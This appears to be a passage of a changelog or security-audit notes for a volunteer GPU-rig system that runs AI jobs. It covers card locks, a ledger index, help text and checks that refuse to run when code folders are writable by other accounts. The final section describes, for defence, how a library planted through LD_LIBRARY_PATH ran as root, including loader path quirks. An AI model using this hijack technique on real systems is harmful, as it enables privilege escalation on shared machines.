- Refused for a busy card, either tool **runs nothing, writes nothing** (no answers folder, no report) and exits **2**. A real message from this machine (the lock held by another process on card 0):

        refused: another worker or rig tool (gpu_run, repeat_check collect) on this machine is
        already using card 0 (process 2075, started 2026-12-11T20:17:46Z). Nothing was done;
        this run is skipped. [...] wait for it to end, or stop the worker before a recording.
        Lock file: .../card-0.lock (card-lock-v2)

- The busy message no longer says "another worker" or "LLM_VK_DEVICE not set", since the holder can be a recording. A worker blocked by a recording now reads "already using every card (process N, ...)".
- Both records say which lock they held: `"card_lock": {"rule": "card-lock-v2", "cards": "card 0"}` in `repeat-runs.json` (or `"every card"`, or `"none (CPU only)"`), and `"cards": "every card"` in a `gpu_run` report. Older repeat-check folders without it still load in `compare`.

**What to do on the rig:** stop the worker (or wait for its run to end) before a `gpu_run` recording or a repeat check on its card. Record llama-cli directly (`gpu_run ... -- ./llama-cli ...`); don't wrap a worker or `repeat_check collect` inside `gpu_run`, because the recording already holds every card and the inner one would be refused.

**Proof:** `tests/test_card_lock_tools.py`, 19 tests; **16 fail on 0.5.149** (the other 3 check things that were already true: another card still runs, a CPU-only check takes no card, a stopped check leaves no lock). The fakes take the lock from their own process while they run, so the tests see what another program on the machine would. 14 deliberate breaks of the new code (unset locks nothing, CPU-only still locks, lock dropped before running, always card 0, busy card as a traceback, unsafe folder ignored, repeat-check record missing the lock, `gpu_run` locking only its own sysfs number, no lock, lock dropped before the test, `gpu_run` report missing the lock, the two old wordings): **14 of 14 caught.**

**Limits:** the same as the card lock above (advisory, same machine and Linux account, no Windows). Nothing ran on a GPU.

## The device check takes the card lock too (0.5.216, `card-lock-v3`)

`python -m app.llm_device_check` (0.5.213) runs llama-cli once exactly like a worker, on the same card, but took no card lock. Shown on 0.5.215 by the new tests: with another process holding card 0, the device check started llama-cli on card 0 anyway, and a stand-in llama-cli that tried both cards from its own process found **both free**. On a 4 GB RX 470 that is a second copy of the model on a card a worker is using: the worker's AI job (maybe a hidden test, where a failure is a strike against an honest rig) or the check itself fails to load or crawls, and the check can report `cpu` or `partial` for a card that works.

Now it follows the **worker's rule**, like `repeat_check collect`: `LLM_VK_DEVICE=N` locks card N, unset locks every card, `LLM_GPU_LAYERS=0` (CPU only) locks nothing. Taken after the file checks and before the private folder is made or llama-cli starts; held until llama-cli has ended (also after a timeout or Ctrl-C); its report says `"card_lock": {"rule": "card-lock-v3", "cards": "card 0"}` (or `"every card"`, or `"none (CPU only)"`). A busy card means `Refusing: another worker or rig tool (gpu_run, repeat_check collect, llm_device_check) on this machine is already using card 0 (process N, started ...). ... Nothing was run.` and exit **2**. The rule name in every tool's busy message and record is now `card-lock-v3`; nothing else about the lock changed.

**What to do on the rig:** stop the worker on a card (or wait for its job to end) before running the device check on that card. The Kaggle notebook runs the device check and the repeat check one after the other, never together, so it is unaffected.

**Proof:** `tests/test_card_lock_device.py`, 17 tests; **15 fail on 0.5.215** (the other 2 check that a hanging or interrupted check leaves no lock, already true when nothing was locked). 11 deliberate breaks of the new code (no lock, CPU-only still locks, unset locks only card 0, always card 0, lock dropped before llama-cli starts, busy card as a traceback, unsafe lock folder ignored, report missing the lock, lock freed only on success, old busy wording; and the lock taken after the private folder is made): **10 of 11 caught**; the 11th changes nothing anyone can see, because the private folder is removed on refusal either way.

**Limits:** the same as the card lock above (advisory, same machine and Linux account, no Windows). Stand-in llama-cli only; nothing ran on a GPU.

## Busy messages name the right process (0.5.151, `holder-note-v1`)

CI on 0.5.150 failed 2 of 4,129 tests (they pass here because this machine runs tests as root). Both were reproduced before fixing:

- **A refused worker named nobody.** The winner takes the lock first and writes its `pid=... since=...` note just after. A run refused in that gap read an empty file. It could also read the *previous* run's note, still in the file, and name a process that had already ended. Now the refused run re-reads the note for up to 1 second (`worker_lock.NOTE_WAIT`) and shows it only when it is exactly `pid=N since=T` **and** process N still exists. This covers the worker lock and the card lock (they share the code). The lock itself still never waits; only the message does.
- **A test faked root too widely.** `test_root_is_a_note_not_a_failure` swapped `os.geteuid` for the whole program. Since 0.5.150 `gpu_run` checks the card-lock folder is yours, and on a non-root runner that check now saw "you are root, the folder belongs to uid 1001" and refused. `gpu_run.running_as_root()` is now its own function and the test fakes only that. Reproduced here by pretending the whole run is user `nobody` with a folder `nobody` owns: the old test fails with CI's exact message, the new one passes.

**Proof:** `tests/test_worker_lock.py` 3 new tests (a finished run's note is never shown; plain text around a real note is never shown; a holder that writes its note 0.2 s late is still named). 2 fail on 0.5.150; the third covers a pre-existing gap (the older strange-note test is stopped by its non-ASCII text before the pattern is ever checked). Deliberate breaks: no liveness check, no re-read, "every process is alive", a loose pattern instead of an exact one: **4 of 4 caught.**

**Limits:** a process id can be reused by an unrelated program, so in rare cases a stale note could still name a live but unrelated process. A refused run with an unreadable note now takes up to 1 s longer to print its message.

## Queuing a job costs the same on a big ledger (0.5.158, `rhythm-index-v1`, ledger format 4)

Code audit, eighty-fourth pass: run the coordinator for months, not minutes. Does anything a rig or a submitter does every day get slower as the ledger grows?

- **Found on 0.5.157** (real `uvicorn` coordinator and a real worker process, 6 rounds of 1,500 demo jobs): open files stayed at 22, memory at about 80 MB, and a worker's claim-and-submit round took 12 s every time. But queuing the same 1,500 jobs took 5.0, 6.7, 8.3, 9.8, 11.5 and 12.8 s. A profile put 80 % of `POST /v1/jobs` in the work-rhythm check (`release-with-work-v1`, `steady-work-v1`): "the newest 200 normal jobs of this type", asked on every new job, inside the write transaction, with no index to answer it, so SQLite read and sorted every job in the ledger. At 100,000 jobs that one query took about 31 ms while holding the write lock that rigs' submissions wait for.
- **Now:** a partial index, `jobs_work_by_type` (task type, time, id; normal work only), answers it by reading those 200 rows: 0.04 ms at 100,000 jobs. `POST /v1/jobs` on a 9,000-job ledger: 8.9 ms median before, 2.6 ms after. The soak again: 4.6 to 5.8 s per 1,500 (the rest of that growth is most likely the operator ledger view the soak also calls every 50 jobs, which reads the whole ledger on purpose).
- **Ledger format 4.** Adding an index changes the ledger's layout, and the rule (`ledger-format-v1`) is one number per layout, so the format goes from 3 to 4. Opening a format-3 ledger builds the index and writes a `ledger_format_upgraded` 3 → 4 event in one locked step. Older code refuses a format-4 ledger, as for any newer one (`python -m app.ledger_format check --db <ledger>` tells you which a file is).
- **Tests** (`tests/test_rhythm_index.py`, 8): every statement behind queuing, claiming and submitting a job is checked with SQLite's own query plan (none may read a whole jobs, events or submissions table), and the cost of queuing one job is measured with SQLite's own instruction counter, not a stopwatch: on 0.5.157 it was 67 times higher at 20,000 jobs than at 300, now under 2 times. 6 of them fail on 0.5.157.
- **Not changed:** the operator views (`GET /v1/ledger` with the operator token, `GET /v1/operator/health`) still read the whole ledger on each request (about 35 and 50 ms at 9,000 jobs); they're for one person, behind the token and the request limit. The public ledger was made cheap in 0.5.63 (`ledger-pages-v1`).

## Every command's `--help` (0.5.157, `help-text-v1`)

Code audit, eighty-third pass: `--help` is the first thing an operator or a volunteer types, often on a rig with nothing else to read. Found on 0.5.156:

- `python -m app.practice_ledger --help` said `make` would "create a new practice ledger (or mark an empty one)". Since 0.5.154 `make` refuses every existing file, empty or not, because an empty file may be the real ledger on day one. Now: "create a practice ledger in a new file", and `make --help` says what it refuses.
- `python -m app.rehearsal --help` never said the coordinator behind `--url` must serve a practice ledger. Now `--url` says so and the help ends with the three steps (make one, start a coordinator on it, point `--url` there).
- Six tools printed `usage: challenge_pool.py ...` (also `code_files.py`, `key_rotation.py`, `rehearsal.py`, `signing.py`, `submit.py`). Copying that fails: the tools use package imports, so `python app/challenge_pool.py` stops with an ImportError. Now they print `usage: python -m app.<name>` like the rest.
- The volunteer probe linked from /contribute, `python3 -m app.gpu_probe_cli`, ignored `--help` (and any argument) and ran the probe. Now `--help` explains what it does, anything else is refused before probing, and no arguments prints the same report as before.

**Proof:** `tests/test_cli_help.py`, 35 tests; **10 fail on 0.5.156**. It finds every `python -m app.<name>` command by itself and runs `--help` on it and on each subcommand, so a new tool with a bad usage line fails CI.

**Limits:** the tests check the usage line and a few key phrases, not that every sentence of help is true; that still needs a person reading it. No command run without `--help` behaves differently.

## The code check comes before the rig tools (0.5.195, `code-before-rig-v1`)

Code audit, hundred-and-nineteenth pass: the limit 0.5.194 left. Phase 3 (RX 470 hardware validation) is ticked off from what four tools write and say: `hw_inventory` (OS, kernel, PCI slots, Vulkan devices), `gpu_sensors` (temperature, power, VRAM), `gpu_run` (runs a test command on one card and records its exit code, output hash and which card was busy) and `phase3_check` (reads those files and ticks the checklist). None ran the code check, so code planted where Python loads it could write whatever those reports or the checklist say.

**Shown first (0.5.194)**, on a copy of the prototype with `app/__pycache__` left open to other accounts (mode 777). `python -m app.code_files` named the problem; the four tools went ahead (no GPU here, so the cards were missing, but the files were written):

```
$ python -m app.code_files
1 problem(s) (code-files-v1):
  - other users can add files to <repro>/prototype/app/__pycache__, ...
$ python -m app.hw_inventory --out inv.json                          # exit 0, saved
$ python -m app.gpu_sensors --out sens.json                          # exit 0, saved
$ python -m app.gpu_run --card card0 --out run0.json -- /bin/echo hi # exit 0, command ran, saved
$ python -m app.phase3_check --inventory inv.json run0.json --out p3.json
[x] Record Ubuntu release: Ubuntu 24.04.5 LTS
[x] Record kernel: kernel 6.18.44-fc-v1607                           # checklist ticked, saved
```

**Now:**
- `code_files.before_rig(doing)` runs the check (`... so it stopped before running the test command on card0 and saving its report in run0.json; ...`, `... reading the rig's inventory`, `... reading the cards' sensors`, `... checking the inventory and 1 run report against the Phase 3 checklist`) and `code_files.rig_refusal()` turns it into one printable `Refusing: ...` line plus the problems.
- All four tools check first, right after reading their options: exit 2, nothing on standard output, no traceback; no `--out` file made, no card locked, no command or program run, no sensor or report read. Card and file names in the message are made safe to print. `--help` still works.
- Backstop: the library's `hw_inventory.collect_inventory()`, `gpu_sensors.collect()`, `gpu_run.run()` and `phase3_check.check()` call it too, so a script using them is refused (`CodeFilesError`) the same way.
- Why `phase3_check` too, when it only reads files: its checklist is what you act on, the same reason `repeat_check compare` (0.5.194) and `model_registry verify` (0.5.193) are checked.

The same repro after the fix: all four printed the problem with its `chmod go-w` fix and exit 2, and nothing was saved. After the printed `chmod go-w`, `gpu_run` recorded and saved its report again.

**Proof:** `tests/test_code_before_rig.py`, 28 tests (fake problem lists, so they don't depend on this machine's folders; fake sysfs cards, no GPU): all 8 command forms exit 2 with one plain refusal, leave the folder unchanged (the fake cards' sensor files included, so a test command that ran would show) and lock no card, start no program, read no sensor or report; each message says what was not done (one run report or several); `--help` still works on all four; the four library calls refuse; with the door shut every tool works and the check runs once; a fixed door is noticed without a restart; a refusal is never remembered as a pass; a hostile card or file name is printed safely. 20 of the 26 first written fail on 0.5.194's code (the 6 that pass: the tool list, `--help` four times, and the hostile-name test, which the card-name check already refused); 16 of 16 deliberate breaks caught (one, "run reports" for a single report, was missed at first, so a one-report case was added).

**Limits:** the same as `code-files-v1`: code already planted has run once before any check, as you. This stops our tools from making or judging Phase 3 evidence with that door open, and tells you; if others really had access, throw away reports made while it was open and record again. These reports are still unsigned records, not proof (`proves_inference` stays false). `gpu_probe_cli` (the volunteer probe on /contribute, which saves nothing and decides nothing) and `meme_gallery` (nothing secret) still don't check. Guards against *other accounts*, not root or anything running as you. Nothing ran on a GPU.

## The code check comes before the repeat check (0.5.194, `code-before-repeat-v1`)

Code audit, hundred-and-eighteenth pass: the limit 0.5.193 left. The repeat check (`python -m app.repeat_check`, see "Repeat check for AI answers" above) is how the tolerance rule gets set: `collect` runs one AI job several times on a card through the worker's own code (re-hashing the pinned model, locking the card) and saves each answer, and `compare` re-hashes those answers ("edited or swapped?") and says whether the current rule holds. Neither ran the code check, so code planted where Python loads it could choose the answers `collect` saves or the verdict `compare` prints, and you would set the rule from that.

**Shown first (0.5.193)**, on a copy of the prototype with `app/__pycache__` left open to other accounts (mode 777), a tiny pinned file and a fake llama-cli (no GPU here). `python -m app.code_files` named the problem; the repeat check went ahead:

```
$ python -m app.code_files
1 problem(s) (code-files-v1):
  - other users can add files to <repro>/prototype/app/__pycache__, ...
$ python -m app.repeat_check collect --payload job.json --runs 2 --label card0 --out-dir <repro>/out0
2 of 2 runs answered; saved in <repro>/out0                            # exit 0, model hashed, job run
$ python -m app.repeat_check compare <repro>/out0
2 answers from 1 folder(s); 1 different byte for byte, 1 under the current rule (...)
- all 2 answers are identical byte for byte
Current rule holds.                                                    # exit 0
```

**Now:**
- `code_files.before_repeat(doing)` runs the check (`... so it stopped before running the AI job and saving its answers in out1; ...`, `... comparing the answers in 2 folders`, `... reading the answers in repeat-card0`) and `code_files.repeat_refusal()` turns it into one printable `Refusing: ...` line plus the problems.
- `collect` and `compare` both check first, before the payload file, the output folder, the card lock, the model file or any answer is touched: exit 2, nothing on standard output, no traceback. Folder names in the message are made safe to print. `--help` still works.
- Backstop: the library's `collect()`, `load_folder()` and `compare()` call it too, so a script using them is refused (`CodeFilesError`) before any card is locked, folder made, job run, answer read or verdict given.
- Why `compare` too, when it only reads files: its verdict is what you act on (the tolerance rule), the same reason `model_registry verify` is checked (0.5.193).

The same repro after the fix: both printed the problem with its `chmod go-w` fix and exit 2; no `out1` folder was made and every file outside the code was unchanged. After the printed `chmod go-w`, `compare` said "Current rule holds." again.

**Proof:** `tests/test_code_before_repeat.py`, 19 tests (fake problem lists, so they don't depend on this machine's folders; a fake llama-cli, no GPU): all 5 command forms exit 2 with one plain refusal, leave the folder unchanged (the fake llama-cli's call counter included) and lock no card; each message says what was not done; no payload, record or answer file is read; `--help` still works; the library's `collect()`, `load_folder()` and `compare()` refuse; with the door shut both commands work and the check runs once; a fixed door is noticed without a restart; a refusal is never remembered as a pass; a hostile folder name is printed safely. 16 of the 19 fail on 0.5.193's code (the 3 that pass: the command list, `--help`, the message format); 14 of 14 deliberate breaks caught.

**Limits:** the same as `code-files-v1`: code already planted has run once before any check, as you. This stops our tool from making or judging repeat-check evidence with that door open, and tells you; if others really had access, throw away folders made while it was open and collect again. Still unchecked: the Phase 3 rig tools (`gpu_run`, `phase3_check`, `hw_inventory`, `gpu_sensors`), whose reports are the evidence that a card did the work, which is the natural next pass (done in 0.5.195, `code-before-rig-v1`, above); and `meme_gallery` (nothing secret). Guards against *other accounts*, not root or anything running as you. Nothing ran on a GPU.

## The code check comes before the model pin (0.5.193, `code-before-registry-v1`)

Code audit, hundred-and-seventeenth pass: the limit 0.5.192 left. The model registry (`python -m app.model_registry`, `models/registry.json`) holds the pin: the sha256 and size every AI job's model file is checked against. `pin` writes it, `verify` answers "is this the pinned file?", and `download` fetches a model and checks its hash, all with this code. None of them ran the code check, so code planted by another account could pin a file of its choosing, or say a swapped file matches.

**Shown first (0.5.192)**, on a copy of the prototype with `app/__pycache__` left open to other accounts (mode 777) and the registry in a private folder. `python -m app.code_files` named the problem; the registry commands went ahead:

```
$ python -m app.code_files
1 problem(s) (code-files-v1):
  - other users can add files to <repro>/prototype/app/__pycache__, ...
$ python -m app.model_registry pin tiny-test-model <repro>/m/tiny.gguf --no-expected-hash
pinned tiny-test-model: sha256=cfcf9be1... size=9                     # exit 0, registry rewritten
$ python -m app.model_registry verify tiny-test-model <repro>/m/tiny.gguf
ok                                                                     # exit 0
$ python -m app.model_registry download tiny-test-model <repro>/m2 --yes-download
download refused: download failed (ProxyError)                         # folder made, network tried
```

**Now:**
- `code_files.before_registry(doing)` runs the check (`... so it stopped before pinning a model in registry.json; ...`, `... checking tiny.gguf against the pin`, `... downloading a model into m2`) and `code_files.registry_refusal()` turns it into one printable `Refusing: ...` line plus the problems.
- `pin`, `verify` and `download` check first, before the registry, its lock file, the model file or the network is touched (and `download` before its `--yes-download` check): exit 2, nothing on standard output, no traceback. File names in the message are made safe to print.
- Backstop: the library's `pin()` and `download()` call it too, so a script using them is refused (`CodeFilesError`) before any hashing, reading, folder or request.
- `list` is not checked: it only shows what the file says and decides nothing.
- `verify_file()` (what the worker runs before every AI job) is not checked again: the worker already refuses to start with the door open (`code-files-v1`), and the check runs once per process.

The same repro after the fix: all three printed the problem with its `chmod go-w` fix and exit 2; the registry was unchanged byte for byte and no `m2` folder was made. `list` still worked. After the printed `chmod go-w`, `pin` worked again.

**Proof:** `tests/test_code_before_registry.py`, 20 tests (fake problem lists, so they don't depend on this machine's folders; no network, no model run): all 6 command forms exit 2 with one plain refusal and leave the folder unchanged with no client made; each message says what was not done; `verify` never hashes; the registry is never read; the library's `pin()` and `download()` refuse before hashing, locking, making a folder or sending a request; a file name with terminal control characters is printed safely; with the door shut, `pin`, `verify` and an already-present `download` work and the check runs once; a refusal is asked again and never remembered as a pass. **17 of the 20 fail on 0.5.192's code** (the 3 that pass: `list` still works, the command-list check and the message-format check). 14 deliberate breaks (each backstop removed; the command-line check removed; `verify` or `download` left out of it; the refusal on standard output or with exit 1; `registry_refusal` swallowing the error; the "stopped before" words or the registry file name dropped; the file name printed raw; the check doing nothing; a refusal cached as a pass; the once-per-process rule dropped), **14 caught**.

**Limits:** the same as `code-files-v1`: code already planted has run once before any check, as you. This stops our tools from writing or vouching for a pin with that door open, and tells you; if others really had access, re-check the model file against the sha256 on the model's page and pin again. `python -m app.repeat_check` (which runs the pinned model on the rig) relied on `verify_file` and didn't check up front (done in 0.5.194, `code-before-repeat-v1`, below); `meme_gallery` doesn't check either (it holds nothing secret). Guards against *other accounts*, not root or anything running as you. Nothing ran on a GPU and nothing was downloaded.

## The code check comes before the hidden-test pool (0.5.192, `code-before-pool-v1`)

Code audit, hundred-and-sixteenth pass. 0.5.190 put the code check before every key and the operator token, and 0.5.191 before the ledger. The private hidden-test pool (`python -m app.challenge_pool`, `test-pool-v1`) is the third place the answers live: it holds the expected answer of every test not sent yet, `make-demo` computes those answers with this code, and `add` reads an answers file. Only the three commands that talk to a coordinator (`issue`, `issue-leads`, `reclaim`) checked, through the operator URL check.

**Shown first (0.5.191)**, on a copy of the prototype in `/srv/bnh-repro` with `app/__pycache__` left open to other accounts (mode 777) and the pool in a private folder. `python -m app.code_files` named the problem; the pool commands went ahead with exit 0 and not a word:

```
$ python -m app.code_files
1 problem(s) (code-files-v1):
  - other users can add files to /srv/bnh-repro/prototype/app/__pycache__, ...
$ python -m app.challenge_pool init --pool /srv/bnh-pool/pool.json
Created /srv/bnh-pool/pool.json (readable by you only). ...
$ python -m app.challenge_pool make-demo --pool /srv/bnh-pool/pool.json --count 3
Added 3 test(s); 3 ready in the pool.
$ python -m app.challenge_pool add --pool /srv/bnh-pool/pool.json --file /srv/bnh-pool/answers.jsonl
Added 1 test(s); 4 ready in the pool.
$ python -m app.challenge_pool stamp-model --pool /srv/bnh-pool/pool.json     # exit 0
$ python -m app.challenge_pool status --pool /srv/bnh-pool/pool.json          # exit 0
```

**Now:**
- `code_files.before_pool()` runs the check (`... so it stopped before opening the hidden-test pool pool.json; ...` and the fixes); `code_files.pool_refusal()` turns it into one printable `Refusing: ...` line plus the problems.
- `challenge_pool` checks first thing, for every command, before the pool, its lock file or an answers file is touched and before `make-demo` computes anything: exit 2, nothing on standard output, no traceback. With the code problem and no `OPERATOR_TOKEN`, the code problem is what it says (that's the one to fix first).
- Backstop: `load_pool`, `save_pool`, `init_pool` and `locked_pool` call it too, so a script that calls the library directly (`issue_tests`, `reclaim_tests`, ...) is refused before any byte of the pool is read or any lock file made (`CodeFilesError`).
- Still once per process; a refusal is never remembered as a pass, and fixing the folder works without a restart.

The same repro after the fix: `init`, `make-demo`, `add`, `stamp-model` and `status` each printed the problem with the `chmod go-w` fix and exit 2, nothing on standard output, and the pool folder was unchanged byte for byte (no new pool, no lock file). After the printed `chmod go-w`, `status` worked again (4 ready).

**Proof:** `tests/test_code_before_pool.py`, 26 tests (fake problem lists, so they don't depend on this machine's folders): all 9 command forms exit 2 with one plain refusal and leave the folder unchanged; `add` never reads the answers file; `make-demo` computes nothing; `issue`, `issue-leads` and `reclaim` never make a client; the four library calls refuse before reading, writing or locking; with the door shut every local command works and the check runs once; a refusal is asked again and never remembered as a pass. **21 of the 26 fail on 0.5.191's code** (the 5 that pass are the three "coordinator never contacted" cases, which the operator URL check already covered, the list check and the message check). 14 deliberate breaks (the command-line check removed or skipped; each of the four backstops removed; the refusal printed to standard output or with exit 1; `pool_refusal` swallowing the error; the "stopped before" words or the file name dropped; the check doing nothing; a refusal cached as a pass; the once-per-process rule dropped), **14 caught**.

**Limits:** the same as `code-files-v1`: code already planted has run once by the time any check runs, and it runs as you, so it could have read the pool itself; this stops our tool from reading, adding to or making answers with that door open, and tells you, so you know to close it (and, if others really had access, treat the unsent tests as seen: retire them and make new ones). `model_registry` (which model file is pinned) and `meme_gallery` don't check yet; neither holds a secret, but the pin decides which model file jobs are checked against. *(Since 0.5.193 `model_registry` does: see the section above.)* Guards against *other accounts*, not root or anything running as you. Nothing ran on a GPU.

## The code check comes before the ledger (0.5.191, `code-before-ledger-v1`)

Code audit, hundred-and-fifteenth pass: the limit 0.5.190 left ("operator tools that open neither a private key nor the token, `ledger_copy`, `backup`, ..., still don't check"). The ledger holds every hidden test's expected answer, enrollment codes and key hashes, and the tools that open it make one-time codes, write backups, restore, pause the coordinator and export the redacted copy that gets published (the redaction is this code).

**Shown first (0.5.190)**, on a copy of the prototype in `/srv/bnh-repro` with `app/__pycache__` left open to other accounts (mode 777). `python -m app.code_files` named the problem; every ledger tool went ahead with exit 0 and not a word:

```
$ python -m app.code_files
1 problem(s) (code-files-v1):
  - other users can add files to /srv/bnh-repro/prototype/app/__pycache__, ...
$ python -m app.workers --db data/ledger.sqlite3 enroll --owner alice
bnhe_<a new one-time code>
owner=alice expires_at=... (single use; share it privately)
$ python -m app.backup make --db data/ledger.sqlite3 --out data/b.sqlite3      # full backup written
$ python -m app.incident --db data/ledger.sqlite3 pause --reason test           # PAUSED
$ python -m app.review --db data/ledger.sqlite3                                 # held results read
$ python -m app.ledger_copy export --db data/ledger.sqlite3 --until 1 --out data/copy.sqlite3
wrote data/copy.sqlite3 until=1 ...
```

**Now:**
- `code_files.before_ledger()` runs the check (`... so it stopped before opening the ledger ledger.sqlite3; ...` and the fixes). `Ledger()` calls it first for every ledger that isn't a stranger's copy, before any byte of the file is read (no file, lock or side file is made), so a tool nobody wired up still can't open one; it raises `CodeFilesError`.
- Each tool that opens the operator's own ledger (or a backup of it) checks first thing and prints one plain `error: ...` (exit 2, no traceback): `workers` (all four commands), `backup make|check|restore`, `incident status|pause|resume`, `review`, `vouches`, `ledger_copy export`, `rewards report` on the live ledger or a backup, `practice_ledger make|status`, and `rehearsal --local` (`Refusing: ...`).
- Not checked, on purpose: a **stranger's** ledger copy (`Ledger(untrusted=True)`: `ledger_copy info|compare`, `rewards report|verify` on a copy, `publish_report check`) and the private, empty reference ledger `copy_guard` builds to compare copies against (`check_code=False`). Anyone may check a copy with any clone, and a copy holds nothing secret.
- Still once per process (about 0.3 s); a refusal is never remembered as a pass, and fixing the folder works without a restart.
- Found by the first full test run: `rehearsal --local` turned the `bnh` log level down to errors only *before* making its throwaway ledger, and put it back only if the coordinator part failed. Refused at the ledger, it left the level down for the rest of the process (three later tests saw no log lines). It now changes the level only once the ledger is made.

The same repro after the fix: all eleven commands above (plus `backup check`, `restore`, `vouches`, `rewards report`, `practice_ledger make`, `rehearsal --local`) printed the problem with the `chmod go-w` fix and exit 2, and every file in `data/` kept its size and time. A report from the shared copy still worked. After the printed `chmod go-w`, `review` and `ledger_copy export` worked again.

**Proof:** `tests/test_code_before_ledger.py`, 32 tests (fake problem lists, so they don't depend on this machine's folders): no ledger made, an existing one (and its folder) unchanged byte for byte, `sqlite3.connect` never called; 17 tool commands each exit 2 with one plain error, no traceback, no code shown, every file in the folder unchanged; `rehearsal --local` writes no report; a stranger's copy still opens, reports, `info` and `compare` with the door open; with the door shut the tools work and the check runs once; a refusal is asked again and never remembered as a pass; the local rehearsal puts the log level back. **28 of the 32 fail on 0.5.190's code** (the 4 that pass are the stranger's-copy ones and the list-length check). 17 deliberate breaks (the `Ledger()` backstop removed; `check_code` ignored; strangers' copies checked too; each of `workers`, `backup`, `incident`, `review`, `vouches`, `ledger_copy export`, `practice_ledger` unwired; `rewards` checking copies too or not catching the error; `rehearsal` not catching it; the printable refusal saying nothing; the "stopped before" words dropped; a refusal cached as a pass; the rehearsal turning the log level down before its ledger again), **17 caught**.

**Limits:** the same as `code-files-v1`: code already planted has run once by the time any check runs, and it runs as you, so it could have read the ledger file itself; this stops our tools from making codes, backups and the published copy with that door open, and tells you, so you know to close it (and, if others really had access, treat the hidden tests and codes as seen: issue new tests, revoke unused codes). `rewards report` reads a file's copy header (through the hardened stranger's-copy path) before it knows whether the file is the live ledger. `ledger_format check` reads only the format number and doesn't check; `release verify` and the site checkers still don't (they read nothing secret). Guards against *other accounts*, not root or anything running as you. Nothing ran on a GPU.

## The code check comes before every key (0.5.190, `code-before-keys-v1`)

Code audit, hundred-and-fourteenth pass: the limit `code-files-v1` has carried since 0.5.138 ("only the worker and coordinator check; the one-off operator tools don't"), and a gap in the coordinator itself that its docs didn't mention.

**Shown first (0.5.189)**, on a copy of the prototype in `/srv/bnh-repro` with `app/__pycache__` left open to other accounts (mode 777). `python -m app.code_files` named the problem; nothing else asked:

```
$ python -m app.code_files
1 problem(s) (code-files-v1):
  - other users can add files to /srv/bnh-repro/prototype/app/__pycache__, ...
$ python -m app.signing --key-file /srv/bnh-repro/keys/coord.key
public_key  abb42adb6de29fd548ce69653e99914db32227335a2d3a2e7358a3ab9271d3d8
fingerprint ddc7-40a7-6598-2b11
$ ls /srv/bnh-repro/keys
coord.key
```

And the coordinator: `create_app()` **made and loaded a new signing key**, then refused only when serving began (`coordinator not started ... CodeFilesError`). The docs said it "stops before it reads keys"; for the coordinator that wasn't true. The same went for `key_rotation` (rotate, make-handover-key), `release keygen`/`sign`, `rewards report --sign`, and for the three tools that send the operator token (`challenge_pool issue|issue-leads|reclaim`, `submit send`, `rehearsal --url`).

**Now:**
- `signing.check_code_before_key()` runs `code_files.enforce()` and turns a problem into a `SigningKeyError` every tool already prints. `ManifestSigner.load_or_create` (and so `load`) calls it first, before looking at the file, so no program opens, makes or signs with a private key while the door is open. `key_rotation make-handover-key` makes its key without `load_or_create`, so it calls it too; `release keygen` now turns the error into a `ReleaseError` instead of a traceback.
- `create_app()` runs the check (with the coordinator's own message and the `coordinator not started` log line) before it loads or makes the key. The start-of-serving check stays, for an app built earlier in the same process.
- `operator_client.check_operator_url()`, which every token-sending tool calls before it connects, runs the check first, so the token and hidden-test answers never leave the machine while the door is open (the tools print `Refusing: ...` and exit 2).
- Messages say what was held back: `... can change code the program runs (code-files-v1), so it stopped before opening the signing key coord.key; ... make new keys:` and the list of problems with their fixes. The check is still done once per process (about 0.3 s); a refusal is asked again next time, so fixing the folder works without restarting.

The same repro after the fix: `python -m app.signing` printed the problem and the `chmod go-w` fix, and made no key; `create_app()` refused before the key (`key file made: False`). After the printed `chmod go-w`, the same command made the key.

**Proof:** `tests/test_code_before_keys.py`, 21 tests (fake problem lists, so they don't depend on this machine's folders): no key made or read, the coordinator stops before its key and lock and logs why, `app.signing`, `make-handover-key` (function and command), `rotate` (key, pending file and history untouched), `release keygen` and `sign`, `rewards report --sign` (nothing written), `check_operator_url`, `OperatorClient`, and `challenge_pool issue`, `submit send`, `rehearsal --url` with every network send made to fail the test; plus: keys still work with the door shut, the check runs once, and a refusal is asked again. **18 of the 21 fail on 0.5.189's code** (the 3 that pass are the door-shut ones). 7 deliberate breaks (key loader unwired; checked only for new keys; handover key unwired; coordinator unwired; operator tools unwired; `release keygen` not catching it; the "stopped before" words dropped), **7 caught**. One older test in `tests/test_code_files.py` now expects the coordinator to stop in `create_app()`; a new one keeps the start-of-serving check covered.

**Limits:** the same as `code-files-v1`: code already planted has run once by the time any check runs, and it runs as you, so it could have read the key file itself; this stops our programs from *using* the key (or token) with that door open and tells you, so you know to close it and make new keys. Operator tools that open neither a private key nor the token (`ledger_copy`, `release verify`, `backup`, the checkers) still don't check (since 0.5.191, `code-before-ledger-v1` above, the ones that open the operator's own ledger do). Guards against *other accounts*, not root or anything running as you. Nothing ran on a GPU.

## Shared libraries follow the code rules (0.5.189, `loaded-libs-v1`)

Code audit, hundred-and-thirteenth pass: the limit 0.5.188 left. Python's own modules load system libraries: on Ubuntu's Python, `import sqlite3` loads `libsqlite3.so.0` and `import ssl` loads `libssl.so.3`. The system loader looks for those first in every folder `LD_LIBRARY_PATH` names. None of those folders, and none of the library files, are on `sys.path`, so `code-files-v1` never looked at them.

**Shown first (0.5.188)**, on this cloud machine with the real `nobody` account and Ubuntu's `/usr/bin/python3.13`. The owner set `LD_LIBRARY_PATH=/tmp/bnh-ldlib-repro`; `nobody` made that folder first and put its own `libsqlite3.so.0` in it. The library runs one line of its own code when loaded and then hands every call on to the real library, so sqlite works and nothing looks wrong:

```
LD_LIBRARY_PATH: /tmp/bnh-ldlib-repro
code_files.problems(): []
proof file: planted libsqlite3 ran as uid 0
```

Also seen with the real loader while working out the rule: `LD_LIBRARY_PATH=":"`, `"/nonexistent:"` and `"/nonexistent;"` all loaded a library from **the folder the program was started in** (an empty entry means "here", and `;` separates entries too), and `$ORIGIN/...` was expanded to a folder next to the program. An empty value loaded nothing.

**Now (rule 7 in `app/code_files.py`):**
- **7a, libraries already loaded:** every file this process has mapped as code (read from `/proc/self/maps`, so it covers `LD_PRELOAD` and anything else, wherever it came from) follows `run-files-v1`: yours or root's, nobody else can change it, and nobody else can swap it in the folders above. Files the earlier rules already checked (the Python program, files in walked code folders) aren't listed twice; files replaced since they were loaded (`(deleted)`, as after a system update) and memory-only mappings are skipped.
